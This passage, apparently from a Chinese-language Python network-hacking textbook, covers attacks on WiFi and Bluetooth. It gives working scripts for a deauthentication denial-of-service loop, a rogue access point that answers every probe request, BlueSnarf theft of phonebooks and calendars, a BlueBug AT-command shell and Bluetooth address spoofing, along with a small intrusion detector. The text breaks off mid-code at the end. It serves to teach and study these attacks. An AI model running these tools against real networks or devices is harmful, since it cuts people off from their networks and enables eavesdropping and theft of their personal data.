WPA2 实现了 802.11i 标准，并使用 **AES**（高级加密标准）作为分组密码，密钥长度为 128、192 或 256 位。它利用了 **CCMP**（带有 CBC-MAC 的计数器模式）协议。认证仍然基于 **EAPOL**，分为 PSK 和企业两种模式，与 WPA1 相同。与 WPA1 相比，WPA2 最大的优势在于使用 AES 而非 RC4，以及使用更强的哈希算法来检测篡改，因此它不再依赖于弱 CPU。

除了字典攻击、暴力破解和彩虹表攻击外，作者只知道 Hole 196 漏洞。Hole 196 利用了广播流量未签名的事实，因此无法验证源地址。攻击者向广播地址发送一个数据包，并将接入点地址伪造为源地址。因此，所有客户端都会用其成对临时密钥进行响应。作为前提，攻击者必须完全登录到 WPA2 网络并拥有组临时密钥。此攻击在 DEF CON 18 会议上进行了演示。演示幻灯片可在此处找到：www.defcon.org/images/defcon-18/dc-18-presentations/Ahmad/DEFCON-18-Ahmad-WPA-Too.pdf。

目前，WPA2 网络的安全性仅取决于所选密码的质量、WiFi 设备的源代码以及其他软件组件。由 20 个大小写字母、数字和特殊符号组成的密码应足以保护私人网络。对于更关键的基础设施，应额外通过使用 VPN 来保护访问。

### 8.11 WiFi 数据包注入

如果你想将自己构造的 802.11 数据包发送到 WiFi 网络中，你需要一个允许数据包注入的驱动程序和一个兼容的芯片组。Atheros 是常见的选择，但其他芯片组也是可能的。根据芯片组的不同，你需要选择 Hostap、MadWifi、Ath5k 或 Ath9k 等驱动程序。

你可以通过执行 `lspci` 或 `lsusb` 命令（取决于它是内置网卡还是 USB 设备）来找出设备的芯片组。如果你没有得到任何有用的信息，那么你可能不是 root 用户，或者你应该查看 `dmesg` 命令的输出。

如果你已经拥有 Atheros 芯片组，你自己安装的 Ath9k 驱动程序和数据包注入功能将开箱即用。否则，你将需要修补驱动程序的源代码并重新编译。所需的补丁可以在 Aircrack-NG 源代码树中找到，位于 [www.aircrack-ng.org](http://www.aircrack-ng.org) 下。当然，你还需要下载驱动程序的源代码。如果你没有 Atheros 芯片组，作者建议尝试 Madwifi 驱动程序，因为它支持的芯片组列表很长，请查看 [madwifi-project.org/wiki/Compatibility](http://madwifi-project.org/wiki/Compatibility)。

例如，对于本书，我们将修补官方 Linux 内核源代码中包含的较旧的 Ath5k 驱动程序。尽管如此，由于开发速度很快，你应该下载最新版本的源代码。你可以在此处找到它们：[wireless.kernel.org/en/users/Download](http://wireless.kernel.org/en/users/Download)。

通过 `tar xvf <file>` 解压 wireless.kernel.org 和 aircrack-ng.org 的存档，并进入 WiFi 驱动程序文件夹后，你可以按照以下步骤进行修补、编译和安装：

```
patch -p1 < aircrack-ng/patches/ath5k-injection-2.6.27-rc2.patch
make
make install
```

最后，你可以使用新驱动程序测试数据包注入是否正常工作。为此，需要将网卡设置为监听模式。

```
airmon-ng start wlan0
aireplay-ng --test mon0
```

如果你没有遇到任何错误，你应该会看到如下输出：

```
16:37:00  Trying broadcast probe requests...
16:37:00  Injection is working!
```

如果你遇到任何问题，请查阅优秀的 Aircrack wiki。你可以在那里找到详细的入门指南：[www.aircrack-ng.org/doku.php?id=getting_started](http://www.aircrack-ng.org/doku.php?id=getting_started)。

### 8.12 模拟 WiFi 客户端

从客户端的角度来看，WiFi 连接是如何运作的？它是如何找到正确的网络并加入的？这就是以下代码要研究的内容。

为了能够同时嗅探和注入，你需要借助 `airbase-ng` 将你的 WiFi 设备设置为监听模式。

```
airmon-ng start wlan0
```

这将创建新的设备 mon0，该设备将在后续使用。
为了更好地理解，你应该听取建议，运行像 Wireshark 这样的嗅探器。对于 Wireshark，你可以使用显示过滤器 `wlan.fc.type_subtype != 0x08 && wlan.fc.type_subtype != 0x1c` 来过滤掉烦人的信标和清除数据包。

```python
#!/usr/bin/python

from scapy.all import *

station = "d0:01:5f:1e:21:f3"
ssid = "LoveMe"
iface = "wlan0"

# probe request
pkt = RadioTap() / \
    Dot11(addr1='ff:ff:ff:ff:ff:ff',
          addr2=station, addr3=station) / \
    Dot11ProbeReq() / \
    Dot11Elt(ID='SSID', info=ssid, len=len(ssid))
print "Sending probe request"
res = srp1(pkt, iface=iface)
bssid = res.addr2
print "Got answer from " + bssid

# authentication with open system
pkt = RadioTap() / \
    Dot11(subtype=0xb,
          addr1=bssid, addr2=station, addr3=bssid) / \
    Dot11Auth(algo=0, seqnum=1, status=0)
print "Sending authentication"
res = srp1(pkt, iface=iface)
res.summary()

# association
pkt = RadioTap() / \
    Dot11(addr1=bssid, addr2=station, addr3=bssid) / \
    Dot11AssoReq() / \
    Dot11Elt(ID='SSID', info=ssid) / \
    Dot11Elt(ID="Rates", info="\x82\x84\x0b\x16")

print "Association request"
res = srp1(pkt, iface=iface)
res.summary()
```

首先，发送一个探测请求数据包，询问环境中是否存在名为 LoveMe 的网络以及由谁提供服务。函数 `srp1()` 创建一个数据包，在第二层发送它并等待回复。回复数据包保存在变量 `res` 中，我们打印该数据包的源地址。

WiFi 数据包的基本结构总是相同的。**RadioTap** 构成第一层，定义了使用的频率、信道和传输速率。在其之上，**Dot11** 包含了源地址、目标地址和接收地址。也可以通过设置 `type` 和 `subtype` 属性来定义数据包类型和子类型，但如果你不设置，Scapy 将根据下一层（在本例中是 **Dot11ProbeReq**）来填充空缺。一些数据包还需要一个扩展头，通过 **Dot11Elt** 附加，可以包含诸如 SSID 或支持的传输速率等信息。

接下来我们发送一个认证数据包，通知接入点我们希望通过开放系统认证进行连接。希望回复的数据包通过应用 `summary()` 方法被打印出来。

最后，发送一个关联请求数据包，以完成登录到未加密接入点的过程。

### 8.13 取消认证

接下来，我们将开发一个 WiFi DOS 工具，该工具将阻止客户端连接到网络，类似于 TCP RST 守护进程。我们通过构造一个取消认证数据包来实现这一点，该数据包被发送到客户端或广播地址，并将接入点地址设置为伪造的源地址。作为连接终止的原因，我们声称接入点已关闭。有关更多取消认证原因代码及其描述，请查看表 8.2。

```python
#!/usr/bin/python

import time
from scapy.all import *

iface = "mon0"
timeout = 1

if len(sys.argv) < 2:
    print sys.argv[0] + " <bssid> [client]"
    sys.exit(0)
else:
    bssid = sys.argv[1]

if len(sys.argv) == 3:
    dest = sys.argv[2]
```

## 8.13 Deauth攻击

表 8.2 Deauth原因代码

| 代码 | 名称 | 描述 |
| :--- | :--- | :--- |
| 0 | noReasonCode | 无原因 |
| 1 | unspecifiedReason | 未指定原因 |
| 2 | previousAuthNotValid | 客户端已关联但未认证 |
| 3 | deauthenticationLeaving | 接入点离线 |
| 4 | disassociationDueToInactivity | 客户端会话超时 |
| 5 | disassociationAPBusy | 接入点负载过重 |
| 6 | class2FrameFromNonAuthStation | 客户端尝试在未认证的情况下发送数据 |
| 7 | class2FrameFromNonAssStation | 客户端尝试在未关联的情况下发送数据 |
| 8 | disassociationStaHasLeft | 客户端已转移到另一个接入点 |
| 9 | staReqAssociationWithoutAuth | 客户端尝试在未认证的情况下关联 |

```python
17 else:
18     dest = "ff:ff:ff:ff:ff:ff"
19
20 pkt = RadioTap() / \
21     Dot11(subtype=0xc,
22           addr1=dest, addr2=bssid, addr3=bssid) / \
23     Dot11Deauth(reason=3)
24
25 while True:
26     print "Sending deauth to " + dest
27     sendp(pkt, iface=iface)
28     time.sleep(timeout)
```

构造的数据包在一个无限循环中发送，但每次迭代我们等待`timeout`秒。这里的默认超时值为1，以确保确实无法建立任何连接。

检测Deauth攻击最简单的方法是使用像Wireshark这样的嗅探器，并应用显示过滤器`wlan.fc.subtype == 0x0c`。作者所知的唯一保护方法是完全切换到802.11w，因此这是一个设计上的安全缺陷。管理帧不会被加密。然而，目前尚不清楚兼容802.11w的硬件何时能上市。

### 8.14 Wifi中间人攻击

在成功重建Wifi客户端的登录过程后，我们现在编写一个程序，等待探测请求数据包，并伪造一个探测响应数据包进行回复，就好像它是一个为所有请求的网络提供服务的接入点。随后，完整的登录机制被模拟出来。然后我们将所有网络的所有客户端绑定到我们的主机。为简单起见，我们省略了伪造数据帧以及模拟DHCP服务器和典型接入点上实现的其他类似服务。如果攻击在您这边没有正常工作，您可能离请求的客户端太远，或者您所在区域的流量太高，导致Scapy响应太慢。后者可以通过使用参数`-s`启动工具来过滤单个SSID，并额外设置`-a`将其限制为单个客户端来规避。

```python
1  #!/usr/bin/python
2
3  import os
4  import sys
5  import time
6  import getopt
7  from scapy.all import *
8
9  iface = "wlan0"
10  ssid_filter = []
11  client_addr = None
12  mymac = "aa:bb:cc:aa:bb:cc"
13
14
15  # 从ELT头中提取速率和扩展速率
16  def get_rates(packet):
17      rates = "\x82\x84\x0b\x16"
18      esrates = "\x0c\x12\x18"
19
20      while Dot11Elt in packet:
21          packet = packet[Dot11Elt]
22
23          if packet.ID == 1:
24              rates = packet.info
25
26          elif packet.ID == 50:
27              esrates = packet.info
28
29          packet = packet.payload
30
31      return [rates, esrates]
32
33
34  def send_probe_response(packet):
35      ssid = packet.info
36      rates = get_rates(packet)
37      channel = "\x07"
38
39      if ssid_filter and ssid not in ssid_filter:
40          return
41
42      print "\n\nSending probe response for " + ssid + \
43          " to " + str(packet[Dot11].addr2) + "\n"
44
45      # addr1 = 目标地址, addr2 = 源地址,
46      # addr3 = 接入点
47      # dsset 设置信道
48      cap="ESS+privacy+short-preamble+short-slot"
49
50      resp = RadioTap() / \
51          Dot11(addr1=packet[Dot11].addr2,
52               addr2=mymac, addr3=mymac) / \
53          Dot11ProbeResp(timestamp=time.time(),
54                        cap=cap) / \
55          Dot11Elt(ID='SSID', info=ssid) / \
56          Dot11Elt(ID="Rates", info=rates[0]) / \
57          Dot11Elt(ID="DSset",info=channel) / \
58          Dot11Elt(ID="ESRates", info=rates[1])
59
60      sendp(resp, iface=iface)
61
62
63  def send_auth_response(packet):
64      # 不要回复我们自己的认证包
65      if packet[Dot11].addr2 != mymac:
66          print "Sending authentication to " + packet[Dot11].addr2
67
68          res = RadioTap() / \
69              Dot11(addr1=packet[Dot11].addr2,
70                   addr2=mymac, addr3=mymac) / \
71              Dot11Auth(algo=0, seqnum=2, status=0)
72
73          sendp(res, iface=iface)
74
75
76  def send_association_response(packet):
77      if ssid_filter and ssid not in ssid_filter:
78          return
79
80      ssid = packet.info
81      rates = get_rates(packet)
82      print "Sending Association response for " + ssid + \
83          " to " + packet[Dot11].addr2
84
85      res = RadioTap() / \
86          Dot11(addr1=packet[Dot11].addr2,
87               addr2=mymac, addr3=mymac) / \
88          Dot11AssoResp(AID=2) / \
89          Dot11Elt(ID="Rates", info=rates[0]) / \
90          Dot11Elt(ID="ESRates", info=rates[1])
91
92      sendp(res, iface=iface)
93
94
95  # 此函数为每个捕获的数据包调用
96  def handle_packet(packet):
97      sys.stdout.write(".")
98      sys.stdout.flush()
99
100     if client_addr and packet.addr2 != client_addr:
101         return
102
103     # 收到探测请求？
104     if packet.haslayer(Dot11ProbeReq):
105         send_probe_response(packet)
106
107     # 收到认证请求
108     elif packet.haslayer(Dot11Auth):
109         send_auth_response(packet)
110
111     # 收到关联请求
112     elif packet.haslayer(Dot11AssoReq):
113         send_association_response(packet)
114
115
116 def usage():
117     print sys.argv[0]
118     print """
119     -a <addr> (可选)
120     -i <interface> (可选)
121     -m <source_mac> (可选)
122     -s <ssid1,ssid2> (可选)
123     """
124     sys.exit(1)
125
126
127 # 解析参数
128 if len(sys.argv) == 2 and sys.argv[1] == "--help":
129     usage()
130
131 try:
132     cmd_opts = "a:i:m:s:"
133     opts, args = getopt.getopt(sys.argv[1:], cmd_opts)
134 except getopt.GetoptError:
135     usage()
136
137 for opt in opts:
138     if opt[0] == "-a":
139         client_addr = opt[1]
140     elif opt[0] == "-i":
141         iface = opt[1]
142     elif opt[0] == "-m":
143         my_mac = opt[1]
144     elif opt[0] == "-s":
145         ssid_filter = opt[1].split(",")
146     else:
147         usage()
148
149 os.system("iwconfig " + iface + " mode monitor")
150
151 # 开始嗅探
152 print "Sniffing on interface " + iface
153 sniff(iface=iface, prn=handle_packet)
```

首先，网卡被设置为监听模式，并借助Scapy函数`sniff()`读取网络流量。为每个数据包调用的函数`handle_packet()`确定数据包的类型。如果我们捕获到一个探测请求，函数`send_probe_response`会发送一个探测响应回去。由于使用了Dot11Elt头，我们定义了诸如SSID、传输速率（Rates）、信道（DSset）和扩展传输速率（ESRates）等属性。传输速率通过应用函数`get_rates()`从探测请求数据包中提取，该函数遍历所有Elt头直到找到传输速率。如果找不到任何传输速率，它将返回默认值，代表1、2、5.5和11 MBit的传输速率。其他Elt头和传输速率值可以借助Wireshark从真实的Wifi流量中提取。

如果函数`handle_packet()`收到一个认证数据包，函数`send_auth_response`将被执行，并首先检查它是否由我们自己发送，因为认证阶段不知道不同类型的请求和响应数据包。这些数据包仅在seqnum的值上有所不同，1代表请求，2代表响应。

捕获到关联数据包时，函数`send_association_response()`被触发，它创建一个关联响应数据包，并附加额外的Elt头来设置传输速率。注意参数AID=2，它与认证数据包的seqnum选项具有类似的作用。

### 8.15 无线入侵检测

作为最后一个练习，我们将编写一个非常基础的无线入侵检测系统，该系统能够检测我们刚刚实现的Deauth DOS攻击以及中间人攻击（也称为SSID欺骗）。

```python
#!/usr/bin/python

import time
from scapy.all import *

iface = "wlan0"

# Nr of max probe responses with different ssids from one addr
max_ssids_per_addr = 5
probe_resp = {}

# Nr of max deauths in timespan seconds
nr_of_max_deauth = 10
deauth_timespan = 23
deauths = {}

# Detect deauth flood and ssid spoofing
def handle_packet(pkt):
    # Got deauth packet
    if pkt.haslayer(Dot11Deauth):
        deauths.setdefault(pkt.addr2, []).append(time.time())
        span = deauths[pkt.addr2][-1] - deauths[pkt.addr2][0]

        # Detected enough deauths? Check the timespan
        if len(deauths[pkt.addr2]) == nr_of_max_deauth and \
            span <= deauth_timespan:
            print "Detected deauth flood from: " + pkt.addr2
            del deauths[pkt.addr2]

    # Got probe response
    elif pkt.haslayer(Dot11ProbeResp):
        probe_resp.setdefault(pkt.addr2, set()).add(pkt.info)

        # Detected too much ssids from one addr?
        if len(probe_resp[pkt.addr2]) == max_ssids_per_addr:
            print "Detected ssid spoofing from " + pkt.addr2

            for ssid in probe_resp[pkt.addr2]:
                print ssid
            print ""
            del probe_resp[pkt.addr2]


# Parse parameter
if len(sys.argv) > 1:
    iface = sys.argv[1]

# Set device into monitor mode
os.system("iwconfig " + iface + " mode monitor")

# Start sniffing
print "Sniffing on interface " + iface
sniff(iface=iface, prn=handle_packet)
```

函数 `handle_packet()` 检查数据包是否为Deauth数据包。如果是，它会将数据包的时间戳和源地址记录在列表 `deauth_times` 和 `deauth_addrs` 中。如果列表 `deauth_times` 中的条目数量达到了变量 `nr_of_max_deauth` 定义的值，则会进一步检查时间戳。第一个和最后一个条目之间的时间差不得小于变量 `deauth_timespan` 定义的时间跨度，否则该流量将被归类为攻击，程序将转储所有涉及的源地址。之后，列表 `deauth_times` 和 `deauth_addrs` 将被清空。

然而，如果函数 `handle_packet()` 收到的是Probe-Response数据包，它会将其与源地址和SSID一起保存在一个集合中。如果该集合的条目数量达到了变量 `max_ssids_per_addr` 定义的值，则会打印出为该源地址记录的所有SSID，然后从字典 `probe_resp` 中删除该源地址。

大多数接入点只管理单个网络，但也存在可以服务多个网络的设备，因此您应该根据您的环境将变量 `max_ssids_per_addr` 的值调整为一个有意义的值，以最小化误报。

### 8.16 工具

#### 8.16.1 WiFuzz

WiFuzz 是一个802.11协议模糊测试工具。该工具使用Scapy及其 `fuzz()` 函数向接入点发送经过篡改的数据包。通过它可以配置哪些协议（Probe-Request、Association、Authentication等）应该被模糊测试。

该项目的源代码可以在互联网上找到：[code.google.com/p/wifuzz/](http://code.google.com/p/wifuzz/)。

#### 8.16.2 Pyrit

Pyrit (pyrit.googlecode.com) 是一个WPA/WPA2暴力破解工具。其专长在于充分利用CPU的所有核心，并同时使用显卡的GPU进行破解，这使得每秒探测的密钥数量从40个（1.5 GHz单核CPU）增加到89,000个。可选地，Pyrit可以将预计算的密钥保存在数据库中，以进一步加速破解过程，因此99.9%的时间用于计算密钥，只有0.1%用于比较。

#### 8.16.3 AirXploit

AirXploit (github.com/balle/airxploit) 是一个基于事件的无线网络漏洞利用框架。这意味着AirXploit会搜索Wifi或蓝牙网络，一旦发现新设备，就会生成一个事件，该事件会触发一个或多个插件。插件在新设备上运行，并可以执行诸如收集信息、尝试通过漏洞利用入侵，或者在Wifi AP的情况下，借助Aircrack-NG尝试破解WEP密钥等操作。

该框架完全用Python编写，可以通过自定义插件进行扩展。然而，该项目仍处于alpha状态，因此WEP破解代码尚不稳定。

## 感受蓝牙

**摘要** 蓝牙是一种无线语音和数据传输技术，可以内置于手机、PDA、USB闪存盘、键盘、鼠标、耳机、打印机、车载电话设备、导航系统、新型现代广告海报、雨伞等设备中。与红外线不同，蓝牙不依赖于直接的视线连接设备。在硬件条件良好的情况下，它甚至可以穿透墙壁工作，因此可以与Wifi相媲美，因为它也在 **2.4 GHz** 频率上进行无线电通信。

人们将设备分为1类、2类和3类，它们具有不同的范围。**3类** 设备的无线电通信距离仅为 **1米**，**2类** 设备可达 **10米**，而 **1类** 设备甚至可达 **100米**。

蓝牙的设计非常注重安全性。连接可以加密和认证。蓝牙地址由设备固件设置，而不是由操作系统内核设置，这使得地址欺骗更加困难，但并非不可能。尽管注重安全性，过去在诺基亚和西门子等厂商的许多蓝牙实现中还是出现了各种漏洞。现在，无线电设备出现在最疯狂的地方似乎已成常态；例如房屋、车库或车门的钥匙。

### 9.1 协议概述

**基带** 由无线电接口构成。它在 **2.4 GHz** ISM频段（2400–2483.5 MHz）上工作，信号强度为1–100 mW，范围为1–100米。使用合适的天线，可以将范围扩展到一英里。基带被划分为 **79个信道**，每秒切换频率1600次。这被称为 **跳频**：它提高了抗干扰能力，并使嗅探更加困难（图9.1）。

**SCO**（面向同步连接）创建用于 **语音传输** 的同步、面向连接的点对点连接。**ACL**（异步无连接）则实现用于 **数据传输** 的同步或异步、无连接的点对点连接。SCO和ACL都在蓝牙设备的固件中实现。

**LMP**（链路管理器协议）可以与 **以太网** 相媲美。它实现了48位长的蓝牙源地址和目标地址，并负责 **链路建立**、**认证** 以及 **加密**。LMP也在蓝牙硬件的固件中实现。

**HCI**（主机控制接口）实现了 **与蓝牙固件的接口**。例如，它用于向固件中的链路管理器发送L2CAP数据包、读取硬件特性以及更改其配置。**HCI是在操作系统中实现的最低层**。通信是面向数据包和连接的。

**L2CAP**（逻辑链路控制和适配协议）类似于 **IP**，因此其主要任务是数据的 **分片**、**组管理** 以及 **实现更高层的协议**，如RFCOMM、SDP或BNEP。

**RFCOMM** 模拟串行线路。它不仅用于访问串行设备，如手机中的调制解调器。更高层的协议如OBEX依赖于它。它更类似于 **TCP**，因为它为不同的应用实现了信道。通过信道，可以访问程序，在蓝牙中称为配置文件。总共有 **30个信道**。

**BNEP**（蓝牙网络封装协议）**封装IPv4、IPv6或IPX数据包**。其常见任务是隧道传输TCP/IP。在Linux上，这通过pand实现。BNEP建立在L2CAP之上。

**SDP**（服务发现协议）可用于 **查询远程设备的服务**。SDP不一定列出所有可用服务，因此服务必须注册才能被列出。SDP建立在L2CAP之上。

**OBEX**（对象交换），顾名思义，它是为传输对象而发明的。人们必须区分OBEX-Push和OBEX-Ftp配置文件。**OBEX-Push** 通常用于即时临时数据传输，如发送vcard。**OBEX-Ftp** 因此更像FTP，用于同步整个目录结构。OBEX建立在RFCOMM之上。

### 9.2 所需模块

Python有两种不同的蓝牙实现：PyBluez和lightblue。我们将两者都使用，因为没有一个单独实现所有所需的功能。在这两者中，lightblue的功能最多。PyBluez除了支持Linux的BlueZ外，还支持Mac OS X和S60兼容手机的蓝牙API。

因此，PyBluez 只能在 Linux/Bluez 或 Windows 配合 Widcomm 协议栈的环境下运行。
要安装 Python 模块，您可能需要先设置蓝牙库。在 Debian 或 Ubuntu 上，可以通过执行以下命令完成：

```
apt-get install libbluetooth
```

在 Arch-Linux 上，只需安装 Bluez 数据包即可。

```
pacman -Sy bluez
```

遗憾的是，PyBluez 无法通过 pypi 获取，因此您必须从 [code.google.com/p/pybluez/downloads/list](http://code.google.com/p/pybluez/downloads/list) 手动下载源代码，并手动安装或借助您发行版的包管理器进行安装。在 Arch-Linux 上，该包名为 python-pybluez。
最后，您需要设置 lightblue，但这可以通过常规方式完成：

```
pip install lightblue
```

现在，我们准备好大干一场了！

### 9.3 蓝牙扫描器

首先，您需要启动您的蓝牙设备。在 Linux 上，这可以通过命令 `hciconfig hci0 up` 完成。
之后，您可以通过执行 `hcitool scan` 进行查询扫描，列出周围所有其他蓝牙设备。
使用 Python 同样简单！

```
#!/usr/bin/python

import lightblue

for device in lightblue.finddevices():
    print device[0] + " " + device[1]
```

函数 `finddevices()` 返回一个元组列表，其中第一个元素是硬件地址，第二个包含名称，第三个是设备类型的整数表示。
通过设置可选参数 `getnames=False`，您可以跳过名称解析，因为这可能需要相当长的时间，蓝牙会为了解析每个名称而建立一个额外的连接。

### 9.4 SDP 浏览器

Lightblue 的 SDP 模块提供的信息比 Pybluez 的对应模块少，因此对于此任务，我们将优先使用 Pybluez。

通过 SDP（服务发现协议），可以查询蓝牙设备提供了哪些服务。它返回有关服务运行的通道、使用的协议、服务名称和简短描述的信息。所需的 Python 代码如下所示。

```
#!/usr/bin/python

import bluetooth
import sys

if len(sys.argv) < 2:
    print "Usage: " + sys.argv[0] + " <addr>"
    sys.exit(0)

services = bluetooth.find_service(address=sys.argv[1])

if(len(services) < 1):
    print "No services found"
else:
    for service in services:
        for (key, value) in service.items():
            print key + ": " + str(value)
        print ""
```

方法 `find_service` 接收目标地址作为参数，并返回一个服务列表。此列表包含字典，其条目是服务的上述属性。

使用 SDP 浏览服务的 Linux 命令是 `sdptool browse <addr>`。

### 9.5 RFCOMM 通道扫描器

每个服务都可以通过 SDP 列出，但这并非强制要求。因此，我们现在编写一个 RFCOMM 扫描器，它将尝试访问所有 30 个通道，以查看目标地址上实际运行着什么。RFCOMM 扫描类似于蓝牙的端口扫描器，但极其基础。它会对每个通道进行完全连接，没有数据包技巧，什么都没有。如果它连接到一个需要进一步授权的通道，被扫描设备的所有者将被要求授权，对于加密的链路层甚至需要输入密码。如果所有者选择不授权连接，则套接字连接将关闭。用户交互需要时间。

我们可以利用这段时间来确定端口是真正关闭还是被过滤。技巧是在执行 `connect` 之前调用 `alarm` 函数。如果 `connect` 调用在 `timeout` 秒内没有返回，信号 `SIGALRM` 将被触发，这将执行我们之前通过 `signal(SIGALRM, sig_alrm_handler)` 注册的处理函数 `sig_alrm_handler()`。`sig_alrm_handler` 只是将全局变量 `got_timeout` 设置为 `True`。扫描评估会识别这一点，并将其解释为通道被过滤。

```
#!/usr/bin/python

import lightblue
from signal import signal, SIGALRM, alarm
import sys

channel_status = 0
got_timeout = False
timeout = 2


def sig_alrm_handler(signum, frame):
    global got_timeout
    got_timeout = True


signal(SIGALRM, sig_alrm_handler)

if len(sys.argv) < 2:
    print "Usage: " + sys.argv[0] + " <addr>"
    sys.exit(0)

for channel in range(1, 31):
    sock = lightblue.socket()
    got_timeout = False
    channel_status = 0

    try:
        alarm(timeout)
        sock.connect((sys.argv[1], channel))
        alarm(0)
        sock.close()
        channel_status = 1
    except IOError:
        pass

    if got_timeout == True:
        print "Channel " + str(channel) + " filtered"
        got_timeout = False
    elif channel_status == 0:
        print "Channel " + str(channel) + " closed"
    elif channel_status == 1:
        print "Channel " + str(channel) + " open"
```

函数 `socket()` 打开一个新的套接字，如果没有参数 `proto`，则默认使用 RFCOMM 作为协议，否则可以选择 L2CAP。方法 `connect()` 接收一个包含蓝牙目标地址和通道号的元组。如果连接尝试不成功，它会抛出 IOError 异常。

### 9.6 OBEX

接下来，我们将编写一个小脚本，使用 OBEX 向远程设备发送文件。

```
#!/usr/bin/python

import sys
from os.path import basename
from lightblue.obex import OBEXClient


if len(sys.argv) < 4:
    print sys.argv[0] + ": <btaddr> <channel> <file>"
    sys.exit(0)

btaddr = sys.argv[1]
channel = int(sys.argv[2])
my_file = sys.argv[3]

print "Sending %s to %s on channel %d" % (my_file,
                                            btaddr,
                                            channel)

obex = OBEXClient(btaddr, channel)
obex.connect()
obex.put({'name': basename(my_file)}, open(my_file, "rb"))
obex.disconnect()
```

首先，我们通过调用 OBEXClient 创建一个新的 OBEXClient 对象，并将蓝牙地址和通道作为参数传递给它。方法 `connect()` 尝试连接到指定的元组。如果连接建立，我们使用方法 `put()` 发送文件。第一个参数是一个字典，它定义了文件在远程设备上的名称。第二个参数是一个已打开的二进制文件的文件句柄。最后，关闭连接和套接字。

### 9.7 Blue Snarf 漏洞利用

Blue Snarf 漏洞利用连接到一个 OBEX-Push 配置文件，该配置文件在大多数设备上无需任何身份验证即可实现，并尝试通过发出 OBEX GET 来检索电话簿和日历。

```
#!/usr/bin/python

import sys
from os.path import basename
from lightblue.obex import OBEXClient


if len(sys.argv) < 3:
    print sys.argv[0] + ": <btaddr> <channel>"
    sys.exit(0)

btaddr = sys.argv[1]
channel = int(sys.argv[2])

print "Bluesnarfing %s on channel %d" % (btaddr, channel)

obex = OBEXClient(btaddr, channel)
obex.connect()

fh = file("calendar.vcs", "w+")
obex.get({"name": "telecom/cal.vcs"}, fh)
fh.close()

fh = file("phonebook.vcf", "w+")
obex.get({"name": "telecom/pb.vcf"}, fh)
fh.close()

obex.disconnect()
```

代码与前面的示例几乎相同，只是我们现在尝试通过调用方法 get() 来下载两个文件。该方法需要两个参数：第一个是一个字典，其键名由远程文件的路径组成；第二个参数是一个可写的已打开文件句柄，文件内容将被写入其中。之后，我们不应忘记关闭文件句柄。否则，操作系统无法保证内容已真正写入文件系统。如果攻击成功，您可以在当前目录中找到包含日历和电话簿的 calendar.vcs 和 phonebook.vcf 文件。

### 9.8 Blue Bug 漏洞利用

Blue Bug 漏洞利用走得更远。一些蓝牙设备包含一个隐藏通道，该通道未被 SDP 列出，并且无需任何密码保护即可连接。一旦连接，就可以发送任何 AT 命令，而手机将不加质疑地执行这些命令。这可用于完全远程控制设备，甚至可以做比手机所有者更多的事情。此漏洞利用的可能性从读取电话簿和日历，到读取和发送短信、拨打电话，甚至通过拿起听筒进行完整的房间监控。诺基亚 6310i 是蓝牙黑客最喜欢的手机，它具有最佳的漏洞和最优的性能，BlueBug 可以在通道 17 上找到。整个诺基亚 AT 命令集的文档可以从 [www.codekid.net/doc/AT_Command_Set_For_Nokia_GSM.pdf](http://www.codekid.net/doc/AT_Command_Set_For_Nokia_GSM.pdf) 下载。

```
#!/usr/bin/python

import sys
import lightblue

if len(sys.argv) < 2:
    print sys.argv[0] + " <btaddr> <channel>"
    sys.exit(0)

btaddr = sys.argv[1]
channel = int(sys.argv[2]) or 17
running = True

sock = lightblue.socket()
sock.connect((sys.argv[1], channel))

while running:
    cmd = raw_input(">>> ")

    if cmd == "quit" or cmd == "exit":
        running = False
    else:
        sock.send(cmd)

sock.close()
```

源代码与RFCOMM信道扫描器的代码非常相似，但它只连接到单个信道（默认为17），并且只要用户不输入“quit”或“exit”，就会在无限循环中发送用户接收到的命令。为了读取用户输入，我们使用`raw_input()`函数，该函数可以接收一个提示作为参数。

### 9.9 蓝牙欺骗

长期以来，蓝牙欺骗似乎是不可能的，因为发送方地址与以太网不同，并非由操作系统内核设置，而是由蓝牙芯片的固件设置。对于两种不同的芯片组（CSR和爱立信），存在（或者至少作者不知道其他）允许你设置任何新蓝牙地址的代码。你可以通过运行命令`hcidump -a`来检查你的蓝牙适配器的芯片组。

```python
#!/usr/bin/python

import sys
import struct
import bluetooth._bluetooth as bt

if len(sys.argv) < 2:
    print sys.argv[0] + " <bdaddr>"
    sys.exit(1)

# Split bluetooth address into it's bytes
baddr = sys.argv[1].split(":")

# Open hci socket
sock = bt.hci_open_dev(0)

# CSR vendor command to change address
cmd = [ "\xc2", "\x02", "\x00", "\x0c", "\x00", "\x11",
        "\x47", "\x03", "\x70", "\x00", "\x00", "\x01",
        "\x00", "\x04", "\x00", "\x00", "\x00", "\x00",
        "\x00", "\x00", "\x00", "\x00", "\x00", "\x00",
        "\x00" ]

# Set new addr in hex
cmd[17] = baddr[3].decode("hex")
cmd[19] = baddr[5].decode("hex")
cmd[20] = baddr[4].decode("hex")
cmd[21] = baddr[2].decode("hex")
cmd[23] = baddr[1].decode("hex")
cmd[24] = baddr[0].decode("hex")

# Send HCI request
bt.hci_send_req(sock,
                 bt.OGF_VENDOR_CMD,
                 0,
                 bt.EVT_VENDOR,
                 2000,
                 "".join(cmd))

sock.close()
print "Dont forget to reset your device"
```

首先，我们通过冒号将指定的蓝牙地址分割成其字节。然后，借助pybluez函数`hci_open_dev`，我们打开一个到第一个HCI设备的原始套接字。之后，我们构造了一个非常晦涩和神奇的CSR厂商命令，该命令是作者从BlueZ项目的维护者Marcel Holtmann那里获得的（感谢他！）。现在，我们将新的、待设置的蓝牙地址附加到CSR厂商命令中。重要的是要将蓝牙地址编码为十六进制，否则会设置单个字符的ASCII值。最后，我们通过HCI将命令发送到固件。

更新蓝牙地址后，我们必须重置芯片。这可以通过拔掉适配器并重新插入来简单完成。现在，新的地址应该永久保存在固件中。你可以通过应用相同的程序切换回旧地址。

### 9.10 嗅探

标准蓝牙固件没有混杂模式。因此，使用hcidump等工具，你只能读取自己的流量。

```
hcidump -X -i hci0
```

在Python中，HCI嗅探不幸地没那么简单。为了实现一个HCI嗅探器，我们再次使用pybluez模块。

```python
#!/usr/bin/python

import sys
import struct
import bluetooth._bluetooth as bt

# Open hci socket
sock = bt.hci_open_dev(0)

# Get data direction information
sock.setsockopt(bt.SOL_HCI, bt.HCI_DATA_DIR, 1)

# Get timestamps
sock.setsockopt(bt.SOL_HCI, bt.HCI_TIME_STAMP, 1)

# Construct and set filter to sniff all hci events
# and all packet types
filter = bt.hci_filter_new()
bt.hci_filter_all_events(filter)
bt.hci_filter_all_ptypes(filter)
sock.setsockopt(bt.SOL_HCI, bt.HCI_FILTER, filter)

# Start sniffing
while True:
